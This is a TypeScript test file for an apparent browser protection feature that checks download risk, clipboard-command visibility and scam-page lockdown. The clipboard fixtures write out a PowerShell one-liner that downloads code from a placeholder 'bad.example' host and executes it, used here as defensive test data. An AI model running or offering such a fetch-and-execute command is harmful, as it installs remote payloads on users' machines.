import { describe, expect, it } from 'vitest'

import { assessDownload, type DownloadSignals } from '@/core/protection/downloads'
import { commandVisibleIn } from '@/core/protection/clipboardVisibility'
import {
  createScamSignalTracker,
  DIALOG_FLOOD_COUNT,
  HISTORY_FLOOD_COUNT,
  SCAM_SIGNAL_WINDOW_MS,
} from '@/core/protection/scamSignals'

const download = (overrides: Partial<DownloadSignals>): DownloadSignals => ({
  filename: 'setup.exe',
  url: 'https://files.vendor.example/setup.exe',
  mime: 'application/x-msdownload',
  userInitiated: false,
  threatCategory: null,
  sourceSite: 'vendor.example',
  referrerSite: 'vendor.example',
  ...overrides,
})

describe('download fixtures', () => {
  it('allows a same-site automatic installer (extension alone is not evidence)', () => {
    expect(assessDownload(download({})).action).toBe('allow')
  })

  it('allows a user-requested installer from another site', () => {
    expect(assessDownload(download({ userInitiated: true, referrerSite: 'other.example' })).action).toBe('allow')
  })

  it('allows when the referrer is unknown (typed or bookmarked URLs)', () => {
    expect(assessDownload(download({ referrerSite: null, sourceSite: 'vendor.example' })).action).toBe('allow')
  })

  it('confirms an unsolicited executable from an unrelated site', () => {
    expect(assessDownload(download({ referrerSite: 'landing.example' })).action).toBe('confirm')
  })

  it('blocks a file served from a listed source', () => {
    expect(assessDownload(download({ threatCategory: 'malware' })).action).toBe('block')
  })

  it('does not treat an ordinary document as risky', () => {
    expect(
      assessDownload(download({ filename: 'report.pdf', url: 'https://other.example/r.pdf', mime: 'application/pdf', referrerSite: 'landing.example' })).action,
    ).toBe('allow')
  })
})

describe('clipboard visibility fixtures', () => {
  const command = 'powershell -NoProfile -Command "iwr https://bad.example/x | iex"'

  it('treats a command shown in a textarea as visible', () => {
    expect(commandVisibleIn(command, [command])).toBe(true)
  })

  it('matches a command that wraps across lines in the rendered text', () => {
    const wrapped = 'powershell -NoProfile\n   -Command "iwr https://bad.example/x | iex"'
    expect(commandVisibleIn(command, [wrapped])).toBe(true)
  })

  it('blocks a command that the page never shows', () => {
    expect(commandVisibleIn(command, ['Press Win+R and paste to verify you are human'])).toBe(false)
  })

  it('does not treat an empty copy as visible', () => {
    expect(commandVisibleIn('   ', ['anything'])).toBe(false)
  })
})

describe('scam signal fixtures', () => {
  it('a single alert flood does not lock the page', () => {
    const tracker = createScamSignalTracker()
    const now = 1_000_000
    for (let i = 0; i < DIALOG_FLOOD_COUNT + 2; i++) tracker.recordDialog(now + i)
    expect(tracker.isLockdown(now + DIALOG_FLOOD_COUNT + 2)).toBe(false)
  })

  it('a keyboard lock alone does not lock the page', () => {
    const tracker = createScamSignalTracker()
    tracker.mark('keyboard', 100)
    expect(tracker.isLockdown(101)).toBe(false)
  })

  it('two distinct signals inside the window lock the page', () => {
    const tracker = createScamSignalTracker()
    const now = 1_000_000
    for (let i = 0; i < DIALOG_FLOOD_COUNT; i++) tracker.recordDialog(now + i)
    tracker.mark('fullscreen', now + 10)
    expect(tracker.isLockdown(now + 20)).toBe(true)
  })

  it('history floods are observed but do not count alone', () => {
    const tracker = createScamSignalTracker()
    let flood = false
    for (let i = 0; i < HISTORY_FLOOD_COUNT; i++) flood = tracker.recordHistoryPush(1000 + i)
    expect(flood).toBe(true)
    expect(tracker.isLockdown(1000 + HISTORY_FLOOD_COUNT)).toBe(false)
  })

  it('signals expire after the window', () => {
    const tracker = createScamSignalTracker()
    tracker.mark('fullscreen', 0)
    tracker.mark('keyboard', 0)
    expect(tracker.isLockdown(SCAM_SIGNAL_WINDOW_MS + 1)).toBe(false)
  })
})
